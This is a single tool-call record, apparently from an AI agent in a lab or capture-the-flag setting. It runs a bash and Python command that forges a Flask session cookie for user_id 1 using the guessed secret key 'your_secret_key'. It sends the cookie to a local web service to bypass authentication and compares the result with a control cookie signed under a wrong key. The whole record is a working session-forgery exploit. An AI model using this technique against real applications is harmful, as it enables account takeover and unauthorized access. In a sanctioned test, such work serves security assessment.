# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","accepted-exit-codes":"0","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"python3 - \u003c\u003c'PY'\nfrom flask.sessions import SecureCookieSessionInterface\nfrom flask import Flask\napp=Flask('x'); app.secret_key='your_secret_key'\ns=SecureCookieSessionInterface().get_signing_serializer(app)\nc=s.dumps({'user_id':1})\nopen('/tmp/forged.txt','w').write(c)\nprint(c)\nPY\nC=$(cat /tmp/forged.txt)\necho '--- forged cookie /home ---'\ncurl -s -o /tmp/fh.txt -w 'code=%{http_code} size=%{size_download}\\n' 'http://127.0.0.1:32932/home' -H \"Cookie: session=$C\"\ngrep -o 'Welcome[^\u003c]*' /tmp/fh.txt\necho '--- wrong-key control ---'\nC2=$(python3 -c \"from flask.sessions import SecureCookieSessionInterface; from flask import Flask; a=Flask('x'); a.secret_key='other_secret'; print(SecureCookieSessionInterface().get_signing_serializer(a).dumps({'user_id':1}))\")\ncurl -s -o /dev/null -w 'code=%{http_code} size=%{size_download}\\n' 'http://127.0.0.1:32932/home' -H \"Cookie: session=$C2\"","timeout":40},"identifier":"forge_session_cookie"}
```

